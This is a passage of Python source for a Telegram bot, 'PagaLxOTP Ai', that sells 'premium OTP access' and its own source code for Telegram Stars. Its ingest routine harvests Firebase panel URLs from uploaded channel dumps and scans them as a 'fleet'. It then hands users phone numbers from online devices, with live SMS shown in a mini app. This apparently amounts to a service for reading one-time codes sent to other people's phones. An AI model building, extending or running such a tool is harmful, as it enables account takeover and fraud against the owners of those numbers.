            probe_id, EMOJI_BY_ID.get(probe_id) or "\u2705")
        kb = {"inline_keyboard": [[{"text": "\u00b7", "callback_data": "noop",
                                    "icon_custom_emoji_id": probe_id}]]}
        res = await tg("sendMessage", chat_id=owner_id, text=body, parse_mode="HTML",
                       disable_notification=True, reply_markup=kb)
        if res.get("ok"):
            await tg("deleteMessage", chat_id=owner_id,
                     message_id=res["result"]["message_id"])
        else:
            low = str(res.get("description", "")).lower()
            r2 = await tg("sendMessage", chat_id=owner_id, text=body,
                          parse_mode="HTML", disable_notification=True)
            if r2.get("ok"):
                PREMIUM["icons"] = False
                await tg("deleteMessage", chat_id=owner_id,
                         message_id=r2["result"]["message_id"])
            elif "custom_emoji" in low or "entity" in low or "emoji" in low:
                PREMIUM["text"] = PREMIUM["icons"] = False
    PREMIUM["checked"] = True
    try:
        _write_json(os.path.join(DATA_DIR, "ui.json"),
                    {"text": PREMIUM["text"], "icons": PREMIUM["icons"],
                     "emoji": len(EMOJI_OK), "at": time.time(),
                     "ids": sorted(EMOJI_OK),
                     "by_id": dict(EMOJI_BY_ID)})
    except Exception:
        pass
    log("premium emoji: text=%s icons=%s (%d ids)"
        % (PREMIUM["text"], PREMIUM["icons"], len(EMOJI_OK)))
    return PREMIUM


def _admin_ctx():
    """Built lazily -- app_link/ref_link are defined further down the file."""
    return {
    "DATA_DIR": DATA_DIR,
    "BASE_DIR": BASE_DIR,
    "OWNER_ID": OWNER_ID,
    "OWNER_IDS": list(OWNER_IDS),
    "is_owner": is_owner,
    "FREE_HOURS": FREE_HOURS,
    "MAX_NODES": MAX_NODES,
    "API_BASE": API_BASE,
    "B": B, "KB": KB, "pe": pe, "bar": bar, "RULE": RULE,
    "tg": tg, "log": log, "http": http, "outbound_proxy": outbound_proxy,
    "PREMIUM": PREMIUM, "EMOJI": EMOJI, "_cache": _cache,
    "load_users": load_users, "get_user": get_user, "upsert_user": upsert_user,
    "load_nodes": load_nodes, "save_nodes": save_nodes, "remove_node": remove_node,
    "extract_nodes": extract_nodes, "add_nodes": add_nodes,
    "load_keys": load_keys, "save_keys": save_keys,
    "issue_key": issue_key, "make_custom_key": make_custom_key,
    "custom_keys": custom_keys, "revoke_key": revoke_key,
    "key_status": key_status, "normalize_key": normalize_key,
    "refresh_cache": refresh_cache, "run_coro": run_coro,
    "merge_nodes_now": merge_nodes_now, "kick_refresh": _kick_refresh,
    "fmt_hours": fmt_hours, "fmt_remaining": fmt_remaining,
    "app_link": app_link, "ref_link": ref_link,
    "access_state": access_state, "extend_user": extend_user,
    "reset_user": reset_user, "display_key": display_key,
    "find_key_by_user": find_key_by_user, "save_users": save_users,
    "node_id": node_id, "node_label": node_label,
    "_device_list": _device_list, "_shape": _shape,
    "get_cfg": get_cfg, "set_cfg": set_cfg,
    "backup_cfg": backup_cfg, "backup_cfg_set": backup_cfg_set,
    "backup_targets": backup_targets, "next_backup_at": next_backup_at,
    "build_backup_zip": build_backup_zip, "run_backup_now": run_backup_now,
    "backup_hours": backup_hours,
    "tone_rows": tone_rows, "SUPPORT_BLOCK": SUPPORT_BLOCK,
    "confirm_ref": None,   # filled in by Bot.__init__
    "fleet_stats": fleet_stats, "publish_access": publish_access,
    "force_join_public": force_join_public,
    "check_join": lambda uid: (FLEET.check_user(int(uid)) if FLEET else (True, [])),
    "invoice": None, "deliver_source": None,
    }


ADMIN_CTX = None

# ------------------------------------------------------------------------------
#  FLEET  (every harvested panel scanned server-side, mirrored to the Mini App)
# ------------------------------------------------------------------------------
FLEET = None


def fleet_init():
    """Build the background fleet service once.  It owns the full-directory
    scan, the Firebase stats/catalogue mirror and the force-join checks."""
    global FLEET
    if FLEET is not None:
        return FLEET
    FLEET = fleet_ext.Fleet({
        "DATA_DIR": DATA_DIR,
        "BRAND": BRAND,
        "BOT_TOKEN": BOT_TOKEN,
        "KEY_MIRROR": KEY_MIRROR,
        "log": log,
        "load_nodes": load_nodes,
        "load_users": load_users,
        "upsert_user": upsert_user,
        "load_keys": load_keys,
        "current_key": current_key,
        "node_id": node_id,
        "scan_all": scan_all,
        "run_coro": run_coro,
        "clean_number": clean_number,
        "pick": pick,
        "_key_hash": _key_hash,
        "access_id": access_id,
        "access_uid": access_uid,
        "display_key": display_key,
        "normalize_key": normalize_key,
        "panel": None,
    })
    return FLEET


_FLEET_SNAP = {"at": 0.0, "data": None}


def fleet_stats() -> dict:
    """Snapshot of the fleet counters, memoised for two seconds.

    Every screen that shows the header used to walk the whole catalogue; a
    short cache keeps a screen render from paying for it more than once.
    """
    now = time.time()
    if _FLEET_SNAP["data"] is not None and now - _FLEET_SNAP["at"] < 2.0:
        return _FLEET_SNAP["data"]
    data = None
    try:
        if FLEET is not None:
            data = FLEET.snapshot()
    except Exception:                               # noqa: BLE001
        data = None
    if not isinstance(data, dict):
        nodes = len(load_nodes())
        data = {"pt": nodes, "po": 0, "pf": nodes,
                "dt": 0, "do": 0, "df": 0, "prog": 0, "at": 0}
    _FLEET_SNAP["at"] = now
    _FLEET_SNAP["data"] = data
    return data


def publish_access(uid, ok, missing=None):
    """Push a verified membership answer to the mirror the Mini App reads."""
    try:
        if FLEET is None:
            return
        key = current_key(int(uid))
        if key:
            FLEET.publish_access(key, bool(ok), missing or [], int(uid))
    except Exception as exc:                        # noqa: BLE001
        log("publish_access: %s" % str(exc)[:100])


def force_join_public():
    """Channel list the Mini App renders on its own lock screen."""
    try:
        if FLEET is not None:
            FLEET.publish_fj()
    except Exception:                               # noqa: BLE001
        pass


def build_source_zip() -> str:
    """Sanitised single-file delivery: the whole bot, token stripped."""
    import zipfile
    out = os.path.join(DATA_DIR, "qxo_source.zip")
    scrub = [
        # any Telegram bot token, not just ours -- keeps this file clean too
        (re.compile(r'\d{8,10}:[A-Za-z0-9_\-]{30,}'), "YOUR_BOT_TOKEN_HERE"),
        (re.compile(r'BOT_TOKEN\s*=\s*os\.environ\.get\(\s*"BOT_TOKEN",\s*"[^"]*"'),
         'BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE"'),
    ]
    wanted = ["app.py", "admin_ext.py", "otp_ext.py", "index.html",
              "requirements.txt", "README_PANEL.md", "OTP_FEATURES.md"]
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for name in wanted:
            path = os.path.join(BASE_DIR, name)
            if not os.path.isfile(path):
                continue
            if name.endswith(".py"):
                body = open(path, encoding="utf-8", errors="replace").read()
                for pat, rep in scrub:
                    body = pat.sub(rep, body)
                zf.writestr(name, body)
            else:
                zf.write(path, name)
        zf.writestr("RUN.txt",
                    "PagaLxOTP Ai -- run guide\n"
                    "========================\n\n"
                    "1) pip install -r requirements.txt\n"
                    "2) put your token in app.py (BOT_TOKEN) or export BOT_TOKEN\n"
                    "3) export OWNER_ID=<your telegram id>\n"
                    "4) python3 app.py\n\n"
                    "The admin console opens with /admin.\n")
    return out


#  How many updates may be handled at once.  Telegram delivers a batch per
#  getUpdates call; handling them one by one meant a single slow reply froze
#  the whole queue for everybody.
UPDATE_CONCURRENCY = int(os.environ.get("UPDATE_CONCURRENCY", "8"))
_inflight: set = set()


def _update_chat(u: dict) -> int:
    """Chat id an update belongs to (0 when it carries no chat)."""
    try:
        if "callback_query" in u:
            msg = (u["callback_query"] or {}).get("message") or {}
            return int((msg.get("chat") or {}).get("id") or 0)
        for key in ("message", "edited_message", "channel_post",
                    "chat_join_request", "pre_checkout_query"):
            obj = u.get(key) or {}
            cid = (obj.get("chat") or {}).get("id")
            if cid:
                return int(cid)
    except Exception:                               # noqa: BLE001
        return 0
    return 0


class Bot:
    def __init__(self):
        self.me = {}
        self.offset = 0
        self.state = {}
        self.maps = {}
        self.monitors = {}
        self.kb_sent = set()
        self.running = True
        global ADMIN_CTX
        ADMIN_CTX = _admin_ctx()
        ADMIN_CTX["invoice"] = self.invoice
        ADMIN_CTX["deliver_source"] = self.deliver_source
        ADMIN_CTX["confirm_ref"] = self.confirm_referral
        self.panel = admin_ext.Panel(self, ADMIN_CTX)
        global _PANEL_REF
        _PANEL_REF = self.panel
        # force-join: mirror the two pinned destinations into the console
        # list once, and boot the Firebase-manager input state
        try:
            force_join_seed()
        except Exception as _exc:                # noqa: BLE001
            log("force-join seed failed: %s" % str(_exc)[:90])
        self.fb_wait: dict[int, str] = {}
        try:
            if FLEET is not None:
                FLEET.c["panel"] = self.panel
                threading.Thread(target=FLEET.publish_fj, daemon=True).start()
        except Exception:                           # noqa: BLE001
            pass
        try:
            self.rich = rich_ext.Tour(self, rich_ext.ctx_from(globals()))
        except Exception as _exc:
            log("rich tour disabled: %s" % _exc)
            self.rich = None
        try:
            rich_ui.bind(tg=tg, pe=pe, kb=KB, rule=RULE,
                         banner_url=BANNER_URL, log=log)
        except Exception as _exc:
            log("rich_ui bind failed: %s" % _exc)

    # ------------------------------------------------------------ transport
    async def _heal(self, res, payload, rows, method):
        """One retry chain: premium emoji -> plain text -> plain keyboard.

        Every branch that fires also *remembers* the rejection, so a given
        server only ever costs one extra round trip -- not one per message.
        """
        desc = str(res.get("description", "")).lower()
        if res.get("ok"):
            return res
        text_bad = ("custom_emoji" in desc or "entity" in desc
                    or "can't parse" in desc or "unsupported" in desc)
        btn_bad = ("button" in desc or "icon" in desc or "emoji" in desc
                   or "web_app" in desc)
        if text_bad and PREMIUM["text"]:
            PREMIUM["text"] = False
            payload["text"] = plain(payload.get("text", ""))
            res = await tg(method, **payload)
        if not res.get("ok") and rows and PREMIUM["icons"] and btn_bad:
            PREMIUM["icons"] = False
            _cap_off("icon")
            payload["reply_markup"] = KB(_strip_icons(rows))
            res = await tg(method, **payload)
        # a Bot API build older than the `style` field would reject the whole
        # keyboard -- drop the colour rather than lose the buttons
        if not res.get("ok") and rows and any("style" in b for r in rows for b in r):
            _cap_off("style")
            flat = []
            for r in rows:
                row = []
                for b in r:
                    b = dict(b)
                    b.pop("style", None)
                    row.append(b)
                flat.append(row)
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        # older Bot API builds reject copy_text -- degrade the copy buttons to
        # inert taps instead of losing the whole keyboard
        if not res.get("ok") and rows and any("copy_text" in b for r in rows for b in r):
            _cap_off("copy")
            flat = []
            for r in rows:
                row = []
                for b in r:
                    b = dict(b)
                    if "copy_text" in b:
                        b.pop("copy_text", None)
                        row.append({"text": b.get("text", "\u00b7"),
                                    "callback_data": "noop"})
                    else:
                        row.append(b)
                flat.append(row)
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        return res

    async def send(self, chat_id, text, rows=None, *, reply_to=None,
                   disable_preview=True, edit_id=None):
        # ---- native rich message (sendRichMessage) -----------------------
        # One call carries the <video> banner, headings, tables, <details>
        # and the very same KB(rows) keyboard.  Any failure falls through to
        # the legacy HTML path below, so nothing can regress.
        if _rich_ok():
            try:
                _rr = await rich_ui.send_rich(
                    chat_id, text, rows, edit_id=edit_id,
                    banner=not edit_id, disable_preview=disable_preview,
                    reply_to=reply_to)
                if _rr.get("ok"):
                    _rich_good()
                    self._remember(chat_id, _rr)
                    return _rr
            except Exception as _exc:
                _rich_fail()
                log("rich send skipped: %s" % str(_exc)[:140])
        payload = {
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "HTML",
            "disable_web_page_preview": disable_preview,
        }
        if rows:
            payload["reply_markup"] = KB(rows)
        if reply_to:
            payload["reply_to_message_id"] = reply_to
        if edit_id:
            payload["message_id"] = edit_id
            res = await tg("editMessageText", **payload)
            if res.get("ok"):
                self._remember(chat_id, res)
                return res
            if "not modified" in str(res.get("description", "")).lower():
                return res
            payload.pop("message_id", None)

        res = await tg("sendMessage", **payload)
        res = await self._heal(res, payload, rows, "sendMessage")
        self._remember(chat_id, res)
        return res

    def _remember(self, chat_id, res):
        if res.get("ok") and res.get("result"):
            store = self.maps.setdefault("msg", {})
            # bounded: this used to grow forever on a long-running bot
            if len(store) > 5000:
                store.clear()
            store[(chat_id, res["result"].get("message_id"))] = True

    async def clear_kb(self, chat_id, uid, force: bool = False):
        """Remove the bottom reply keyboard -- the UI is inline-only now.

        Telegram keeps a reply keyboard until it is replaced, so every chat
        that ever received one gets a one-time ReplyKeyboardRemove.  The tiny
        carrier message is deleted immediately, so nothing is left behind.
        """
        if not uid:
            return
        if not force and uid in self.kb_sent:
            return
        try:
            res = await tg("sendMessage", chat_id=chat_id, text="\u00b7",
                           reply_markup={"remove_keyboard": True},
                           disable_notification=True)
            if res.get("ok"):
                self.kb_sent.add(uid)
                mid = (res.get("result") or {}).get("message_id")
                if mid:
                    try:
                        await tg("deleteMessage", chat_id=chat_id, message_id=mid)
                    except Exception:
                        pass
            else:
                log("keyboard remove skipped: %s"
                    % str(res.get("description"))[:90])
        except Exception as exc:
            log("keyboard remove error: %s" % str(exc)[:90])

    async def edit(self, chat_id, message_id, text, rows=None):
        # ---- native rich edit (editMessageText + rich_message) -----------
        if _rich_ok():
            try:
                _rr = await rich_ui.send_rich(chat_id, text, rows,
                                              edit_id=message_id, banner=True)
                if _rr.get("ok"):
                    _rich_good()
                    return _rr
            except Exception as _exc:
                _rich_fail()
                log("rich edit skipped: %s" % str(_exc)[:140])
        payload = {"chat_id": chat_id, "message_id": message_id, "text": text,
                   "parse_mode": "HTML", "disable_web_page_preview": True}
        if rows:
            payload["reply_markup"] = KB(rows)
        res = await tg("editMessageText", **payload)
        if res.get("ok"):
            return res
        if "not modified" in str(res.get("description", "")).lower():
            return res
        payload.pop("message_id", None)
        res = await self._heal(res, payload, rows, "sendMessage")
        self._remember(chat_id, res)
        return res

    async def answer(self, cid, text="", alert=False):
        return await tg("answerCallbackQuery", callback_query_id=cid,
                        text=text[:200], show_alert=alert)

    async def delete(self, chat_id, message_id):
        return await tg("deleteMessage", chat_id=chat_id, message_id=message_id)

    # ------------------------------------------------------------- media
    async def send_media(self, chat_id, media, caption="", rows=None):
        """Send a video / photo / document / animation with the caption and
        keyboard untouched -- premium emoji and inline buttons survive."""
        kind = (media or {}).get("type") or "document"
        method = {"video": "sendVideo", "photo": "sendPhoto",
                  "document": "sendDocument",
                  "animation": "sendAnimation"}.get(kind, "sendDocument")
        field = {"video": "video", "photo": "photo",
                 "document": "document",
                 "animation": "animation"}.get(kind, "document")
        payload = {"chat_id": chat_id, field: media.get("file_id")}
        if caption:
            payload["caption"] = caption
            payload["parse_mode"] = "HTML"
        if rows:
            payload["reply_markup"] = KB(rows)
        res = await tg(method, **payload)
        if not res.get("ok") and rows and any("style" in b for r in rows for b in r):
            flat = [[{k: v for k, v in b.items() if k != "style"} for b in r]
                    for r in rows]
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        if not res.get("ok") and rows and any("copy_text" in b for r in rows for b in r):
            flat = [[({k: v for k, v in b.items() if k != "copy_text"}
                      if "copy_text" in b else b) for b in r] for r in rows]
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        return res

    # ------------------------------------------------------- db restore
    async def restore_backup(self, chat_id, uid, doc) -> bool:
        """Owner drops a snapshot .zip back on the bot -> data/ is rebuilt.

        Returns True when the update was consumed (so the message never falls
        through to the generic handlers).
        """
        if not is_owner(uid) or not doc:
            return False
        name = str(doc.get("file_name") or "snapshot.zip")
        if not name.lower().endswith(".zip"):
            return False
        fid = doc.get("file_id")
        if not fid:
            return False
        import shutil
        import zipfile
        folder = os.path.join(DATA_DIR, "backups")
        os.makedirs(folder, exist_ok=True)
        tmp = os.path.join(folder, "restore-%s.zip" % int(time.time()))
        note = await self.send(
            chat_id, "%s <b>RESTORE STARTED</b>\n<blockquote>reading "
                    "<code>%s</code>...</blockquote>" % (
                        pe("sync", "\U0001f504"), name[:60]))
        mid = ((note or {}).get("result") or {}).get("message_id")
        try:
            info = await tg("getFile", file_id=fid)
            if not info.get("ok"):
                raise RuntimeError(str(info.get("description"))[:150])
            fpath = (info.get("result") or {}).get("file_path") or ""
            if not fpath:
                raise RuntimeError("telegram did not return a file path")
            url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, fpath)
            sess = await http()
            async with sess.get(url, proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=300)) as resp:
                if resp.status != 200:
                    raise RuntimeError("download failed (%s)" % resp.status)
                with open(tmp, "wb") as fh:
                    while True:
                        chunk = await resp.content.read(262144)
                        if not chunk:
                            break
                        fh.write(chunk)
                        if fh.tell() > 300 * 1024 * 1024:
                            raise RuntimeError("snapshot is too large")
            with zipfile.ZipFile(tmp) as z:
                members = [n for n in z.namelist()
                           if os.path.basename(n) == n and n in BACKUP_MEMBERS]
                if not members:
                    raise RuntimeError("no database files inside this archive")
                # keep the live state safe before anything is overwritten
                safety = build_backup_zip("pre-restore")
                for n in members:
                    with z.open(n) as src, open(os.path.join(DATA_DIR, n),
                                                "wb") as dst:
                        shutil.copyfileobj(src, dst)
            try:
                load_cfg()
            except Exception:
                pass
            try:
                _cache["devices"] = {}
                _cache["nodes"] = {}
                _cache["at"] = 0
            except Exception:
                pass
            users = len(load_users())
            keys = len(load_keys())
            log("restore complete from %s (%s files)" % (name, len(members)))
            text = ("%s <b>RESTORE COMPLETE</b>\n%s\n<blockquote>"
                    "users <b>%d</b>\nkeys <b>%d</b>\n"
                    "files <code>%s</code>\n\n"
                    "the previous state was saved as "
                    "<code>%s</code></blockquote>") % (
                pe("check", "\u2705"), RULE, users, keys,
                ", ".join(members), os.path.basename(safety))
            rows = [[B("Admin", "adm", icon="gear"),
                     B("Home", "home", icon="king")]]
            if mid:
                return bool(await self.edit(chat_id, mid, text, rows)) or True
            return bool(await self.send(chat_id, text, rows)) or True
        except Exception as exc:
            log("restore failed: %s" % exc)
            text = ("%s <b>RESTORE FAILED</b>\n<blockquote>%s</blockquote>"
                    % (pe("alert", "\u2757"), str(exc)[:200]))
            rows = [[B("Admin", "adm", icon="gear")]]
            if mid:
                await self.edit(chat_id, mid, text, rows)
            else:
                await self.send(chat_id, text, rows)
            return True
        finally:
            try:
                os.remove(tmp)
            except Exception:
                pass

    # ---------------------------------------------------------- payments
    async def ingest_doc(self, chat_id, uid, doc) -> bool:
        """Owner drops a text / json / html export (e.g. a channel dump) and we
        harvest every firebase panel inside it.  Returns True when consumed."""
        if not is_owner(uid) or not doc:
            return False
        name = str(doc.get("file_name") or "").lower()
        if not name.endswith((".txt", ".json", ".html", ".csv", ".md", ".log")):
            return False
        fid = doc.get("file_id")
        if not fid:
            return False
        try:
            info = await tg("getFile", file_id=fid)
            if not info.get("ok"):
                raise RuntimeError(str(info.get("description"))[:120])
            fpath = (info.get("result") or {}).get("file_path") or ""
            if not fpath:
                raise RuntimeError("no file path")
            url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, fpath)
            sess = await http()
            async with sess.get(url, proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=120)) as resp:
                if resp.status != 200:
                    raise RuntimeError("download %s" % resp.status)
                raw = await resp.content.read(6 * 1024 * 1024)
            text = raw.decode("utf-8", "ignore")
            found = extract_nodes(text)
            if not found:
                await self.send(chat_id,
                                "%s <b>NO PANELS IN THAT FILE</b>\n"
                                "<blockquote><code>%s</code> had no firebase "
                                "urls.</blockquote>" % (
                                    pe("dir", "\U0001f52e"), name[:40]),
                                [[B("Admin", "adm", icon="gear")]])
                return True
            added, total = add_nodes(found)
            await self.send(chat_id,
                            "%s <b>PANELS IMPORTED</b>\n\n<blockquote>file %s\n"
                            "found %d\nnew %d\ntotal %d\n\n<i>Scanning the new "
                            "panels now.</i></blockquote>" % (
                                pe("folder", "\U0001f4c1"), name[:40],
                                len(found), added, total),
                            [[B("Node Health", "adm:on", icon="dir"),
                              B("Admin", "adm", icon="gear")]])
            threading.Thread(target=merge_nodes_now, args=(found,),
                             daemon=True).start()
            return True
        except Exception as exc:
            log("ingest failed: %s" % exc)
            await self.send(chat_id,
                            "%s <b>IMPORT FAILED</b>\n<blockquote>%s</blockquote>" % (
                                pe("alert", "\u2757"), str(exc)[:160]),
                            [[B("Admin", "adm", icon="gear")]])
            return True

    async def invoice(self, chat_id, uid, stars, title, desc, payload):
        """Telegram Stars invoice -- currency XTR, no provider token."""
        stars = max(1, int(stars or 0))
        return await tg(
            "sendInvoice", chat_id=chat_id, title=title[:32],
            description=desc[:255], payload=payload,
            provider_token="", currency="XTR",
            prices=[{"label": title[:32], "amount": stars}],
            start_parameter="pay-%d" % int(uid or 0))

    async def paid(self, msg):
        """A Stars payment cleared -- deliver immediately, no approval step."""
        chat_id = (msg.get("chat") or {}).get("id")
        uid = (msg.get("from") or {}).get("id") or 0
        pay = msg.get("successful_payment") or {}
        payload = str(pay.get("invoice_payload") or "")
        stars = int(pay.get("total_amount") or 0)
        log("payment uid=%s stars=%s payload=%s" % (uid, stars, payload))
        if payload.startswith("src"):
            return await self.deliver_source(chat_id, uid, stars)
        return await self.send(chat_id,
                               "%s <b>PAYMENT RECEIVED</b>\n%s\n"
                               "<blockquote>%d \u2b50 received. Thank you."
                               "</blockquote>" % (
                                   pe("check", "\u2705"), RULE, stars),
                               [[B("Home", "home", icon="king")]])

    async def deliver_source(self, chat_id, uid, stars=0):
        """Build the sanitised source zip and hand it over at once."""
        try:
            path = build_source_zip()
        except Exception as exc:
            log("source zip failed: %s" % exc)
            return await self.send(chat_id,
                                   "%s <b>DELIVERY ERROR</b>\n<blockquote>%s"
                                   "</blockquote>" % (pe("alert", "\u2757"),
                                                      str(exc)[:200]),
                                   [[B("Retry", "u:src", icon="sync")]])
        try:
            self.panel.q("INSERT INTO orders(uid,kind,amount,status,created) "
                         "VALUES(?,?,?,?,?)",
                         (uid, "source", int(stars), "paid", int(time.time())))
        except Exception:
            pass
        caption = (
            "%s <b>SOURCE CODE</b>\n%s\n<blockquote>"
            "paid <b>%d\u2b50</b>\n"
            "your uid <code>%s</code>\n\n"
            "Everything you need is inside: <code>app.py</code>, "
            "<code>admin_ext.py</code>, <code>otp_ext.py</code>, the mini app "
            "and the run guide. Your token is stripped \u2014 drop in your own."
            "</blockquote>" % (pe("gem", "\U0001f48e"), RULE, int(stars), uid))
        res = await self.panel.send_doc(chat_id, path, caption)
        try:
            os.remove(path)
        except Exception:
            pass
        if not res.get("ok"):
            return await self.send(chat_id,
                                   "%s <b>FILE FAILED</b>\n<blockquote>%s"
                                   "</blockquote>" % (
                                       pe("alert", "\u2757"),
                                       str(res.get("description"))[:200]),
                                   [[B("Retry", "u:src", icon="sync")]])
        try:
            await self.send(OWNER_ID,
                            "%s <b>SOURCE SOLD</b>\n<blockquote>uid <code>%s"
                            "</code>\n<b>%d\u2b50</b></blockquote>" % (
                                pe("money", "\U0001f4b0"), uid, int(stars)),
                            [[B("Orders", "adm:payout", icon="moneyout")]])
        except Exception:
            pass
        return res

    # ------------------------------------------------------------ access
    def access(self, uid: int) -> dict:
        state = access_state(uid)
        if not state["started"]:
            start_access(uid)
            state = access_state(uid)
        return state

    async def expired(self, chat_id, uid, edit_id=None):
        text = (
            "%s <b>ACCESS WINDOW CLOSED</b>\n"
            "%s\n"
            "<blockquote>Your free <b>%s hour</b> window has finished.\n"
            "%s Invite a friend \u2014 every new friend re-opens a fresh "
            "<b>%s hour</b> window.</blockquote>\n"
            "%s %s\n"
            "%s <code>%s</code>"
        ) % (pe("hour", "\u23f3"), RULE,
             int(FREE_HOURS),
             pe("spark", "\u2728"), int(FREE_HOURS),
             pe("shield", "\U0001f6e1"), bar(0, 10),
             pe("link", "\U0001f517"), ref_link(uid))
        rows = [[B("Invite & Unlock", "ref", icon="giftbox")],
                [B("My Access", "acct", icon="hour")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)
    def fleet_text(self) -> str:
        """One source of truth: the same counters the Mini App shows."""
        f = fleet_stats()
        devs = _device_list()[0]
        scanned = sum(1 for d in devs if d["number"])
        return ("panels %s <b>%d</b> \u00b7 live <b>%d</b> \u00b7 idle <b>%d</b>\n"
                "devices <b>%d</b> \u00b7 online <b>%d</b> \u00b7 offline <b>%d</b>\n"
                "numbers in cache <b>%d</b> \u00b7 scan <b>%s</b>") % (
            pe("nodes", "\U0001f5c2"), int(f.get("pt") or 0),
            int(f.get("po") or 0), int(f.get("pf") or 0),
            int(f.get("dt") or 0), int(f.get("do") or 0), int(f.get("df") or 0),
            scanned, _cache["scanned_at"] or "\u2014")

    async def home(self, chat_id, uid, name="", edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        urec = get_user(uid)
        # one snapshot per render -- fleet_stats() used to be called four
        # times here, and each call walks the whole fleet catalogue
        fs = fleet_stats()
        key = display_key(uid)
        hours = int(state.get("hours") or FREE_HOURS)
        activated = bool(float(urec.get("access_started_at") or 0.0))
        if activated:
            status = "%s <b>\u0280\u1d07\u1d00\u1d05\u028f</b> \u00b7 <b>%s</b> left" % (
                pe("green", "\U0001f7e2"), fmt_remaining(state["remaining"]))
        else:
            status = "%s <b>\u0280\u1d07\u1d00\u1d05\u028f</b> (\u0274\u1d0f\u1d1b \u1d00\u1d04\u1d1b\u026a\u1d20\u1d00\u1d1b\u1d07\u1d05)" % \
                pe("green", "\U0001f7e2")
        who = (name or urec.get("first_name") or urec.get("username") or "Friend").strip()
        who = who[:28] or "Friend"
        text = (
            rich_ui.hero(
                BRAND,
                subtitle="%s \u029c\u1d07\u029f\u029f\u1d0f <b>%s</b>! "
                         "\u1d21\u1d07\u029f\u1d04\u1d0f\u1d0d\u1d07 \u1d1b\u1d0f "
                         "<b>PagaLxOTP Ai \u0299\u1d0f\u1d1b</b>" % (
                             pe("wave", "\U0001f44b"), who),
                icon="fire",
                tag=pe("rocket", "\U0001f680") + " PREMIUM OTP ACCESS")
            + "\n" + rich_ui.divider()
            + "\n" + rich_ui.sec("Your Access Key", "key")
            + "\n" + rich_ui.kv_table([
                (pe("key", "\U0001f511") + " <b>Key</b>",
                 "<code>%s</code>" % key),
                (pe("hour", "\u23f3") + " <b>Status</b>", status),
                (pe("clock", "\u23f0") + " <b>Validity</b>",
                 "<b>%d Hours</b>" % hours),
                (pe("gift", "\U0001f381") + " <b>Refer Bonus</b>",
                 "<b>+%d Hours</b>" % int(FREE_HOURS)),
                (pe("nodes", "\U0001f5c2") + " <b>Fleet</b>",
                 "<b>%d</b> panels \u00b7 <b>%d</b> live" % (
                     int(fs.get("pt") or 0), int(fs.get("po") or 0))),
                (pe("phone", "\U0001f4f1") + " <b>Devices</b>",
                 "<b>%d</b> online \u00b7 <b>%d</b> total" % (
                     int(fs.get("do") or 0), int(fs.get("dt") or 0))),
            ], head=(pe("chart", "\U0001f4ca") + " <b>FIELD</b>",
                     pe("stats2", "\U0001f4c8") + " <b>VALUE</b>"))
            + "\n" + rich_ui.divider()
            + "\n" + rich_ui.fold(
                "How to earn points",
                rich_ui.bullet("Share your invite link with friends", "link")
                + rich_ui.bullet("Every verified join gives you <b>+%d Hours</b>"
                                 % int(FREE_HOURS), "money")
                + rich_ui.bullet("Claim the free trial <b>once</b> per account",
                                 "gift"),
                icon="money")
            + "\n" + rich_ui.fold(
                "Referral program",
                rich_ui.bullet("Tap <b>Invite &amp; Earn</b> to get your link",
                               "link")
                + rich_ui.bullet("A referral counts only after your friend "
                                 "joins <b>every</b> force-join channel", "check")
                + rich_ui.bullet("Bonus hours land automatically", "spark"),
                icon="gift")
            + "\n" + rich_ui.divider()
            + "\n" + SUPPORT_BLOCK
        )
        rows = [
            # one entry point only: the signed link already carries the key,
            # so a second "Open App" button was pure duplication on the menu
            [B("Open Mini App", webapp=(app_link(uid) or OPEN_APP_URL),
               icon="launch", tone="success")],
            [B("Copy Key", copy=key, icon="key2"),
             B("Show Key", "u:key", icon="key")],
            [B("My Access", "acct", icon="hour"),
             B("Invite & Earn", "ref", icon="giftbox")],
            [B("Points", "u:points", icon="money"),
             B("Redeem Code", "u:redeem", icon="key")],
            [B("Leaderboard", "u:lb", icon="crown"),
             B("Source Code", "u:src", icon="gem")],
            [B("Support", "u:ticket", icon="chat"),
             B("My Tier", "u:tier", icon="crown")],
            [B("Trial Key", "u:trial", icon="giftbox")],
        ]
        if self._fb_can(uid):
            rows.append([B("Firebase Manager", "fb", icon="folder",
                           tone="danger"),
                         B("Admin Console", "adm", icon="gear",
                           tone="danger")])
        tone_rows(rows)
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)
    async def miniapp_only(self, chat_id, uid, edit_id=None):
        """Number generation, the pool and live SMS live in the mini app only."""
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        link = app_link(uid)
        text = (
            "%s <b>MINI APP ONLY</b>\n"
            "%s\n"
            "<blockquote>"
            "Number generation, the number pool and live SMS have moved into "
            "the mini app.\n\n"
            "Your key travels inside the link \u2014 open it once and you are "
            "already signed in."
            "</blockquote>"
        ) % (pe("launch", "\U0001f680"), RULE)
        rows = [
            [B("Open Mini App", webapp=link, icon="launch", tone="success")],
            [B("Home", "home", icon="king")],
        ]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def generate(self, chat_id, uid, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        devices = list(_cache["devices"].values())
        pool = [d for d in devices if d["number"] and d["online"]] or \
               [d for d in devices if d["number"]]
        if not pool:
            text = ("%s <b>NO NUMBER READY</b>\n\n"
                    "<blockquote>The pool is refreshing right now. Try again in "
                    "a few seconds.</blockquote>") % pe("alert", "\u2757")
            return await self.send(chat_id, text,
                                   [[B("Retry", "gen", icon="sync")], [B("Home", "home", icon="king")]],
                                   )
        d = random.choice(pool)
        idx = self.stash(uid, d["id"])
        text = self.device_card(d, "NUMBER GENERATED")
